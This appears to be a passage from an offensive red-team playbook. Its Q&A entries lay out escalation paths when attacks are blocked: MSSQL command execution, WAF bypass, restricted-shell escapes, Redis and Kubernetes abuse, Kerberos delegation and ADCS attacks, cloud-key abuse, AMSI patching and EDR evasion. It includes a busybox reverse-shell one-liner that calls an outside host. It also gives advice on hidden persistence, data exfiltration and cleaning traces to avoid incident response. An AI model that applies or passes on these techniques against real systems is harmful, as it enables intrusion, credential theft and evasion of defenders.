**Q2**: MSSQL `xp_cmdshell` is disabled but I'm sysadmin?
**A2**: If you can `sp_configure`, turn it back on (`sp_configure 'xp_cmdshell', 1; RECONFIGURE`). If `sp_configure` is also restricted, switch to CLR integration (`sp_add_assembly` to load a malicious .NET assembly), or OLE Automation (`sp_OACreate`). Execution primitives in MSSQL are more than just xp_cmdshell.
**Q3**: MySQL UDF can't be loaded (`secure_file_priv` non-empty)?
**A3**: Shift to the "indirect execution via file write" dimension: if you can write to the web root, SSH directory, cron directory, use the "write becomes execution" chain from the previous section. Or use a MySQL-triggered connection to hit back — a malicious MySQL server can read client files via `LOAD DATA LOCAL`. If you can't execute, extract values.
**Q4**: PostgreSQL has no `COPY PROGRAM` privilege and no `pg_read_server_files` — where do I pivot when blocked?
**A4**: Orthogonally shift to the "exploit extensions / reverse connect" dimension: if PG has `dblink`/`postgres_fdw` installed, it may have an SSRF effect — probe intranet PG. Or use `lo_import`/`lo_export` (large objects) to do file reads under a restricted sandbox. When database execution primitives are blocked, network primitives often remain.
**Q5**: Completely no way to RCE?
**A5**: Downgrade to "data looting + credential cashing": what's in the database is often already enough — user table hashes for lateral movement, plaintext passwords in config tables, application keys to forge sessions. SQLi itself is one of the end states; don't insist on getting a shell.
### WAF blocks most payloads
**Q1**: I know where the vuln is, but WAF hit rate is high and several basic payloads are all blocked. What first?
**A1**: Layer-test the WAF: first probe which layer blocks—URL layer? body? header? Cookie? UA? The criterion is to place payload fragments in different locations and see where it passes. If the same payload passes when moved, the WAF only inspects one layer.
**Q2**: WAF inspects every layer, but has different sensitivity to encoding?
**A2**: Use "encoding orthogonality": URL double encoding, Unicode fullwidth, HTML entities, Base64 parameters, chunked fragmentation, multipart segmentation. Many WAFs only decode one layer or don't decode some encoding. Criterion is response changes after changing encoding for same payload.
**Q3**: All encodings tried and still blocked (WAF with semantic parsing)?
**A3**: Switch to "protocol-layer dimension reduction": downgrade HTTP version to HTTP/1.0, add lots of fake headers, send request via chunked with irregular chunks, Content-Length conflict (Request Smuggling side channel). Protocol parsing ambiguity often lets WAF and backend see different payloads.
**Q4**: Protocol layer also holds—where to pivot when blocked?
**A4**: Orthogonally pivot to "go to backend without passing WAF": find origin direct-connect IP (historical DNS, SSL cert SAN, SPF records, Shodan reverse lookup), or find a subdomain/port not behind WAF. WAF only blocks traffic in front of it; bypass it and it's ineffective.
**Q5**: Can't find origin, whole site behind WAF?
**A5**: Switch to slow/low-frequency path: WAF has rate and signature thresholds; spread payload over very low frequency, carrying only a small piece of info each time (one byte of blind injection, one SSRF probe). Trade time to get past WAF. Or find WAF whitelist entry (internal API/partner interface).

### After SSH login, landing in rbash / restricted shell
**Q1**: SSH succeeds but lands in rbash (restricted bash) or similar jail shell; many commands can't run. What to determine first?
**A1**: First look at restriction type: `echo $SHELL`/`echo $0` to see shell name; `compgen -c` or tab completion to see which commands are available; try `cd /` to see if you can change directory, try `PATH=/bin:$PATH` to see if you can change PATH. The criterion determines which layer to bypass.
**Q2**: What are classic rbash bypasses?
**A2**: One is "bypass at startup": when SSHing use `ssh user@host -t "bash --noprofile --norc"` or `-t "/bin/sh"` to directly specify shell, bypassing rbash loading by login shell; second is "bypass while already in rbash": find an allowed interpreter (vi/less/man/awk/find etc.) with embedded shell to escape.
**Q3**: All blocked (even allowed command list is very short)?
**A3**: Switch to "use SSH features as primitives": SSH supports `-o ProxyCommand`, port forwarding, SFTP, SCP. Even if shell is restricted, SFTP channel often can still read/write files, port forwarding can build tunnels. Use SSH protocol itself rather than shell to achieve goal.
**Q4**: Even SFTP disabled, only rbash left—where to pivot when blocked?
**A4**: Orthogonally pivot to "phish credentials/lateral movement": since local machine is restricted, turn to external resources reachable by current identity. Look at history (`.bash_history` if readable, host definitions in `.ssh/config`, known_hosts), find which machines it often connects to, try there. Restricted environment often signals "this account is just a jump box".
**Q5**: Everything restricted, account has no other machine to jump to?
**A5**: Accept this is a pure "informational" foothold, only for confirming reachability and retaining as long-term entry. Don't waste time forcing a bypass; pivot to another entry point or another account.

### Redis/Memcached unauthorized access obtained but normal write paths disabled
**Q1**: Redis unauthorized access succeeds, but writing SSH key, writing crontab, master-slave replication RCE all fail. What to determine first?
**A1**: Determine failure reason: is `CONFIG SET dir` renamed or disabled? Is master-slave replication blocked by renamed command? Is write to path set by `dir` restricted (user permissions, SELinux)? Criterion is specific error for each action. ACL/rename are common protections in newer Redis.
**Q2**: CONFIG renamed but basic read/write still works?
**A2**: Switch to "loot data inside Redis": `KEYS *` full scan, dump sessions, API tokens, business-cached user data in cache. Many apps cache sensitive objects in Redis in plaintext; value no less than RCE.
**Q3**: I really need to land execution, Redis itself gives no write path—where to pivot when blocked?
**A3**: Orthogonally pivot to "use Redis to attack other services": SSRF-style exploitation—Redis can be induced to send arbitrary TCP traffic to other services (`CLUSTER MEET`-like), if intranet has apps depending on Redis they will actively read Redis data, inject malicious deserialization payload (Java ecosystem Jedis+deserialization has history many times).
**Q4**: No other service to attack?
**A4**: Switch to "poison business" dimension: modify critical keys stored in Redis (session, feature flag, rate limit), may achieve privilege escalation/degrade verification/bypass risk control. Not RCE but changes business behavior, equally valid attack surface.
**Q5**: No write permission, read-only?
**A5**: Read-only is enough—just dump data. Accept Redis is only an information primitive, use it as an "intranet large dictionary" and leave after use.

### Have domain credentials but no local shell, which remote execution to choose
**Q1**: Have credentials for a domain account (password/hash/ticket), but haven't landed on any machine. Want to execute code on target machine, choose from SMB/WinRM/DCOM/WMI/RDP/SSH. How to choose?
**A1**: Filter by three dimensions: first account permissions (whether target local admin/Remote Management group); second services open on target (who is reachable on 445/5985/135/3389); third stealth (RDP high noise, psexec drops files, WMI/WinRM relatively light). First port scan to determine candidates, then filter by permissions.
**Q2**: 445 open, account is local admin—use SMB?
**A2**: SMB has several sub-choices: psexec style (start service, drop binary, noisy), smbexec (semi-interactive, slightly lighter), atexec (via at/schtasks scheduled task), wmiexec (via WMI, no dropped files but uses 135/DCOM and temporary SMB share). Criterion is audit strictness and whether interaction is needed.
**Q3**: Want more stealth—use WinRM?
**A3**: WinRM (5985/5986) goes over HTTP, logs stay in WinRM service logs rather than regular security logs, and no files dropped. Prerequisite is target has WinRM enabled and account is in Remote Management Users group. Criterion is port open and authentication passes.
**Q4**: WinRM/SMB both limited (account no permission, port closed)—where to pivot when blocked?
**A4**: Orthogonally pivot to "trigger via share/protocol": even if cannot execute directly, may be able to trigger via UNC path (printer, WebDAV), indirectly execute via Kerberos delegation, modify domain objects via LDAP to make others execute for me. Execution isn't the only means; "change state so system does it for me" is stealthier.
**Q5**: No remote execution works, account permission too low?
**A5**: Switch to "escalate credentials": low-priv account in domain can still do Kerberoast, AS-REP roast, LDAP enumeration for misconfigs, ADCS template abuse. These don't need remote execution permission, only ability to communicate with DC. Attack surface shifts to AD protocol layer.

### Got TGT but constrained delegation limits
**Q1**: I got an account's TGT, S4U2Self/S4U2Proxy want to access target service as arbitrary user—but error. What to determine first?
**A1**: Determine delegation type: unconstrained, constrained (only specific SPNs allowed), resource-based constrained (RBCD, configured by target machine itself). Each exploitation path differs. Use LDAP to query account's `msDS-AllowedToDelegateTo` and target's `msDS-AllowedToActOnBehalfOfOtherIdentity`.
**Q2**: It's constrained delegation but target SPN isn't the service I want?
**A2**: Switch to SPN substitution: Kerberos allows changing sname field in service ticket obtained by S4U2Proxy (historical CVE / intentional protocol feature), as long as KDC doesn't validate specific fields, can change CIFS ticket to HOST/LDAP equivalent service. Criterion is current patch level.
**Q3**: RBCD route: can I create a machine account myself and configure RBCD?
**A3**: If current account has `MachineAccountQuota > 0` or can create machine object in target OU, can create a "proxy machine account", configure its RBCD to target machine, then S4U get ticket. Criterion is MAQ value and OU permissions (CreateChild in ACL).
**Q4**: MAQ = 0, no ACL usable—where to pivot when this is blocked?
**A4**: Orthogonally pivot to "attack ADCS or abuse existing delegation chain": if any ADCS ESC1-11 is exploitable, directly sign certificate and get domain admin; or enumerate all accounts in domain configured for delegation, find a delegation chain I can reach to achieve indirectly. Delegation is a mesh; if one path fails, switch.
**Q5**: Delegation dimension all dead?
**A5**: Switch to "downgrade to ordinary auth abuse": Kerberoast/AS-REP roast, LDAP relay (attack ADWS/LDAP signing not enabled), NTLM relay (attack LDAPS/HTTP CA). Delegation is only part of Kerberos attack surface; NTLM side still has many primitives.

### Got key/token but don't know how to turn into local execution
**Q1**: Via SSRF/file read got a bunch of keys (AWS/GCP/Azure key, Docker registry token, Kubeconfig, Git token), how to turn into execution?
**A1**: By key type: cloud access key → directly call cloud API to start instance/change role; kubeconfig → `kubectl` operate cluster resources; registry token → pull/push malicious image and wait for next deployment; git token → commit malicious code to repo that is auto-deployed. Each is "use legitimate channel to trigger execution".
**Q2**: Have cloud access key, how to get execution fastest?
**A2**: First `sts get-caller-identity` to locate identity and permissions, `iam list-attached-*-policies` to see what can be done. If EC2 permission, RunInstances (self-made user-data with payload); if Lambda permission, UpdateFunctionCode; if SSM permission, SendCommand to existing instance. Choose what permissions allow and least noisy.
**Q3**: Permissions tightly limited by IAM condition, can only read a certain bucket—where to pivot when blocked?
**A3**: Orthogonally pivot to "reading can also find other keys": S3 often stores other services' config/backup/logs, logs often have token leaks. Hierarchical key exploitation is reading from low-priv key to high-priv key, escalating level by level.
**Q4**: Have kubeconfig, permission is ordinary user in some namespace?
**A4**: First `kubectl auth can-i --list` exact permissions, find namespace where can create Pod, start a Pod mounting hostPath `/` or privileged, escape from Pod to node. Or find permission to read secrets, pull other namespace secrets (including ServiceAccount token, escalation dimension).
**Q5**: Permissions extremely small, can't do much?
**A5**: Accept this key's value is only "proof of existence", don't waste on weak key. Turn to find other keys possibly in same leak source, or keep it as persistence backup (keep long-lived hard-to-revoke key).
### Privilege Escalation Stuck — Grind Local or Go Lateral
**Q1**: I've tried every local privilege escalation on a machine and none of them worked. Should I keep going?
**A1**: First estimate "how necessary local is to the objective." If what I want (data, next-hop credentials, AD permissions) isn't necessarily obtainable even with local root, then privilege escalation is pointless. The criterion is to list "what exactly am I missing" — if it's not something that requires root, don't bother escalating.
**Q2**: So what does lateral movement require?
**A2**: It requires "other assets reachable by the current identity." Check `.ssh/config`/`.bash_history`/browser bookmarks/credential managers/`~/.aws`/`~/.kube`/environment variables. Low-privilege users often still have a "cross-machine identity" — skip privilege escalation and switch battlegrounds directly.
**Q3**: The current identity can't connect to other machines, it's bound to just this one?
**A3**: Switch to the "internal network sniffing" dimension: scan the internal network from the current machine to find open services — even without credentials you can try anonymous/unauthorized/default passwords. Many internal services are more fragile than this already-compromised machine. Low privilege + network reachability is often enough to open a new entry point.
**Q4**: Internal scanning yields nothing either — where to turn when walled off?
**A4**: Orthogonally switch to the "ambush and wait" dimension: don't escalate locally, don't go lateral — just drop a persistence hook and wait for the target user/admin to act (modify `.bashrc`, add a systemd user unit, plant a git hook). Some privilege escalations can only be waited for, not actively triggered. Meanwhile use the current time to recon other directions.
**Q5**: Time doesn't allow waiting?
**A5**: Admit this chain stops here and fall back to reprioritizing the project globally. Maybe this machine isn't the critical path at all — delete this node and go back to other entry points. For red teams, "giving up" is a tactic, not a failure.

### Payload Landing Strategy Under AV/EDR
**Q1**: The target machine has obvious EDR (CS/Microsoft Defender/other vendors visible in processes), and I want to land a payload. What to judge first?
**A1**: First judge which layer the EDR detects: file static signatures (signatures/strings)? Memory scanning (AMSI/ETW)? Behavioral API calls (child_process spawn chains)? Network? Each layer corresponds to different evasion. The criterion is to first land an empty payload that "does nothing" to see if it gets killed, then gradually add functionality to locate the trigger point.
**Q2**: Static detection is strict, PE gets killed on landing?
**A2**: Switch to the "fileless" path: don't land the payload on disk, load from memory using existing interpreters (trusted CLR hosts/script engines). Or take the "legitimate tool" path — use LOLBins to accomplish key actions. File-layer EDR can't keep a close eye on memory/legitimate processes.
**Q3**: Memory scanning (AMSI) blocks PowerShell/CLR?
**A3**: Switch to AMSI bypass: patch the first bytes of amsi.dll's AmsiScanBuffer to return clean, hook pre-unload, or switch to a host not connected to AMSI. The premise is that no already-running detector in the current process is watching the amsi memory itself.
**Q4**: The behavior chain is watched tightly, any spawned child process alerts — where to turn when walled off?
**A4**: Orthogonally switch to the "achieve effect without spawn" dimension: data-type needs (read files/query registry/enumerate memory) don't need a new process; network-type needs can self-initiate sockets within the current process. EDR mainly watches spawn chains and sensitive API combinations — same-process language-layer actions have a much smaller trigger surface.
**Q5**: The need truly requires spawn and EDR is strict?
**A5**: Switch to "change machines": if this one is watched tightly, don't force it. Use current credentials to move laterally to a machine with looser policy (old servers in the DMZ, temporary environments, dev machines often lack the same EDR) to run the real payload. EDR coverage is never uniform — find the low ground.

### SELinux/AppArmor Blocking Actions
**Q1**: On Linux there's clearly permission but the operation is denied (`Permission denied` but user capability is sufficient), and SELinux/AppArmor alerts show in logs. What to do?
**A1**: First check the mode: `getenforce` or `aa-status`. In SELinux Permissive mode denials are logged but not blocked (bypassable); Enforcing requires a real bypass. AppArmor is similar. The criterion is whether this command is worth triggering a flood of audit logs.
**Q2**: Enforcing mode, I want to use a path I originally have no permission to operate on?
**A2**: Switch to the "choose actions allowed by the context" dimension: SELinux denies "this domain can't do that thing to that type" — the same domain might be able to do it to another type. List the current process context (`id -Z`) and the target file context to see if there's an equivalent path.
**Q3**: I truly must perform the forbidden action?
**A3**: Switch to the "change domain" dimension: indirectly achieve it through an entry point allowed by a transition (e.g., root user transitioning from initrc_t to another domain). Or find a process already in an allowed domain to inject into. SELinux is a domain network — changing domains is cheaper than breaking policy.
**Q4**: Can't change domain, no process to inject into — where to turn when walled off?
**A4**: Orthogonally switch to the "bypass the MAC layer" dimension: kernel exp to bypass directly (success means ignoring SELinux), or modify policy via kmod loading (if possible), or find misconfigurations in the policy itself (`sesearch` to find anomalous rules). Admit the cost is high and evaluate whether it's worth it.
**Q5**: This action is impossible to complete on this machine?
**A5**: Switch to another machine: policy is configured independently per machine, and another machine with the same role might have looser configuration. Don't waste time hard-bypassing a specific policy.

### Only crontab/systemd/atd Directories Writable
**Q1**: I found a scheduling directory that some root reads (`/etc/cron.d`, `/etc/systemd/system`, at queue) that I can write to. How to use it?
**A1**: First judge trigger frequency and timing. Files in cron.d run at the next time slice (minute-level); systemd units need daemon-reload or restart to take effect (unless triggered via systemctl); the at queue runs at the specified time. The criterion is "can I afford to wait, can I actively trigger it."
**Q2**: cron.d is writable, just drop one that runs every minute?
**A2**: Yes, but note the strict format (must have a user field). Getting it wrong makes the whole crontab refuse to load. Leave yourself a way out — don't modify existing entries, add a separate file; use absolute paths for the executed content (cron's environment PATH is minimal).
**Q3**: systemd unit directory is writable but no permission to reload?
**A3**: Switch to finding timer/path/socket unit types: some unit types (path units monitoring file changes) may already be running — change the exec path they reference and it executes on the next trigger. Or write a user unit to `~/.config/systemd/user/` and wait for systemd --user to auto-load when the target user logs in.
**Q4**: Directory is writable but root's crond/systemd has sandboxing/auditing — where to turn when walled off?
**A4**: Orthogonally switch to the "other writable directories that root will trigger" dimension: logrotate's config fragment directory, apt/yum hooks, mail aliases (`|command` syntax), update-motd. There are far more places in the system that "root will actively read and execute" than just cron/systemd.
**Q5**: All key trigger points are audited?
**A5**: Switch to the "phishing for humans" dimension: write to locations root frequently operates (vim/less config, shell rc, git global config, tmux/screen config) and wait for root to trigger on the next interaction. Passive triggering is stealthier than active triggering.

### Embedded/Network Device Command Injection Limited
**Q1**: Attacking a router/camera/ICS device, the command injection point is confirmed but the environment is busybox and many standard tools are missing. What to judge first?
**A1**: First enumerate which applets busybox supports: `busybox --list` or `ls /bin`. The criterion determines which primitives are usable — many devices have even curl/wget stripped out, but usually keep `nc`/`telnet`/`ftpget`. Don't assume GNU tools exist.
**Q2**: Want a reverse shell but nc has no `-e` (busybox nc often lacks exec)?
**A2**: Use the mkfifo + `/bin/sh` combo: `mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc host port > /tmp/f`. Or use telnet with double pipes. The standard way to reverse shell in a busybox environment is named pipes — don't count on -e.
**Q3**: Filesystem is read-only (squashfs), can't land tools?
**A3**: Switch to the "execute in memory" dimension: use wget/tftp to pull a statically compiled arm/mips binary to `/tmp` (usually tmpfs is writable and executable), or just land in /dev/shm. On devices, tmpfs is the last writable point.
**Q4**: /tmp is also noexec, or no matching binary for the architecture — where to turn when walled off?
**A4**: Orthogonally switch to the "device's own capabilities" dimension: routers have iptables to change routing/open port forwarding; cameras have network streams; ICS has controllable PLC instructions. Don't chase a shell — use the device's inherent capabilities for recon/lateral movement.
**Q5**: Completely no way, can only trigger one short command once?
**A5**: Use this one trigger to do the most valuable thing: dump config files (containing passwords/network topology/credentials) to a readable location and read them out in one go. Embedded device configs are often the most valuable target — more practical than a shell.

### Got a Shell in a Kubernetes Pod, Want the Node
**Q1**: Broke into a pod and got a shell (possibly a web app pod), want to jump to the host node. What to judge first?
**A1**: First look at the pod permission matrix: `cat /var/run/secrets/kubernetes.io/serviceaccount/token` (is an SA token mounted), `ls /var/run/docker.sock` (is docker sock mounted), `mount | grep host` (is a host directory mounted), `capsh --print` (capabilities). Any anomaly is a path.
**Q2**: SA token is mounted, how to read the permission matrix?
**A2**: Call the API with the token: `kubectl auth can-i --list --token=$TOKEN`. Look for permissions to create Pods/DaemonSets/Jobs — if you can create, spin up a privileged Pod (hostPID, privileged, mount host `/`) to jump to the node. SA permissions determine the feasibility of this path.
**Q3**: SA permissions are minimal, no mount anomalies, but can access the metadata service?
**A3**: Switch to the metadata dimension: cloud environment metadata endpoints (169.254.169.254) often leak IAM/instance credentials, which can get you node or whole-cluster credentials. The criterion is whether the address is reachable and whether IMDSv2 enforces hop-limit.
**Q4**: Metadata is also isolated — where to turn when walled off?
**A4**: Orthogonally switch to the "lateral to other pods" dimension: pod-to-pod networks are often flat — scan the internal network for fragile services (unauthorized Redis, unauthorized Consul, old web apps, debug ports in dev environments). The most fragile thing in a cluster is often not the current pod.
**Q5**: Cluster network is strictly isolated (NetworkPolicy), lateral movement also blocked?
**A5**: Downgrade to "data/services within this pod": read the configmaps/secrets it mounts, read the databases it connects to, read credentials in environment variables. Admit you can't break out — treat the pod as a pure information node and leave after using it.

### Only an Arbitrary File Read Primitive, How to Squeeze Maximum Value
**Q1**: I only got "arbitrary file read" (LFI/XXE/path traversal), no write, no execute. How much can this primitive squeeze out?
**A1**: Think of it as "read any path as the target process identity" — extremely valuable. First make a three-tier list: one, "direct credentials" (`/etc/shadow` if permissions suffice, `~/.ssh/id_*`, `~/.aws/credentials`, `~/.docker/config.json`, `~/.git-credentials`); two, "application config" (web app config, DB connection strings, key files); three, "context/memory type" (`/proc/self/environ`, `/proc/*/cmdline`, `/proc/*/maps`). Read in descending order of value.
**Q2**: I can't read shadow (process isn't root), how to find credentials?
**A2**: Switch to "application-layer credentials": web app config files very likely have DB/cache/mail/API passwords in plaintext; `.git/config` has remote URLs possibly containing tokens; framework session keys let me forge sessions offline. Application credentials have a much broader surface than system credentials.
**Q3**: Don't know where the application path is?
**A3**: Go "from known to unknown": first read `/proc/self/cmdline` to get the current process's startup args and find the app path; read `/proc/self/maps` to get the loaded library list; read nginx/apache main config to locate all vhosts and webroots. Use file read for recon — turn unknown paths into known ones.
**Q4**: I need to become RCE, can file read be upgraded?
**A4**: There are several classic paths: read an SSH private key to log in directly (equivalent to RCE); read a session key to forge an admin session then upload from the backend; read DB credentials to connect directly to the database and go DB-layer RCE; read a framework debug key (Werkzeug PIN type) to get a console. The key to upgrading file read is "reading a key that opens a new entry point."
**Q5**: Target files are all unreadable (strict path filtering, only specific suffixes readable) — where to turn when walled off?
**A5**: Orthogonally switch to the "bypass read restrictions" dimension: URL encoding/double encoding/null byte truncation (old versions)/protocol wrapper (php://filter to base64 to bypass suffix checks)/absolute path to relative/symlink escape. Or switch to "read primitive indirectly triggering" — some XXE can trigger SSRF, some LFI can trigger include; extending from "read" to "execute" is done through protocol features.
**Q6**: The read primitive is thoroughly restricted to "can only read a few fixed whitelisted files"?
**A6**: Admit this is already the weakest form — treat it as a "low-frequency information channel": being able to read some log/some status file might still yield some runtime info (logged-in users, error stacks, tokens in logs). Periodically poll changes in whitelisted files and use it as an in-place sensor.
### Foothold Consolidation — When to Stop and Persist
**Q1**: I just got a working shell/credential — should I go deeper next, or persist first?
**A1**: Judge "the stability of the current entry point" and "the exposure risk of the deeper action." If the entry came from an exploit (gone after a reboot/patch), persist first; if the entry is a stable credential (AD account, long-lived token), you can go deeper first. Before noisy deeper actions (kernel exp, running mimikatz), persist first — otherwise if you get interrupted you may not get back in.
**Q2**: Decided to persist first — what form should I choose?
**A2**: Choose along two axes: "how easily audit finds it" and "survives reboot." A webshell is simple but often scanned; an SSH key is stable but easily seen in audit; system-level persistence (cron/systemd/service) survives reboot but needs write permission. Diversify — deploying 2-3 orthogonal types at once is far stronger than a single one.
**Q3**: I'm not sure whether I'll still be detected (worried about existing alerts)?
**A3**: Shift to the "minimal-intrusion observation period" dimension: don't do heavy persistence yet; use low-touch means (change an environment variable, add an alias, swap in a symlink) to leave a hook you can come back through later without an obvious artifact, then wait a while to see how the target reacts. Rushing heavy persistence in easily triggers the full alert set at once.
**Q4**: I want to persist but the current user is about to switch/the process will exit — where do I pivot when blocked?
**A4**: Orthogonally shift to the "parasitize persistence onto another entity" dimension: persistence doesn't have to hang off the current user/process — it can be adding a new user, modifying someone else's shell config, or writing a system-level unit. Make persistence independent of the current temporary execution context.
**Q5**: The environment is very sensitive — any persistence might be found by IR. What do I do?
**A5**: Accept that this kind of target isn't suited to persistence, and switch to "take the data out in one go" mode. Quickly finish information gathering/credential harvesting/key data exfil, then abandon the entry point and clean up traces. Persistence isn't mandatory; in some environments "get in - take - withdraw" is more professional than "get in - stay."
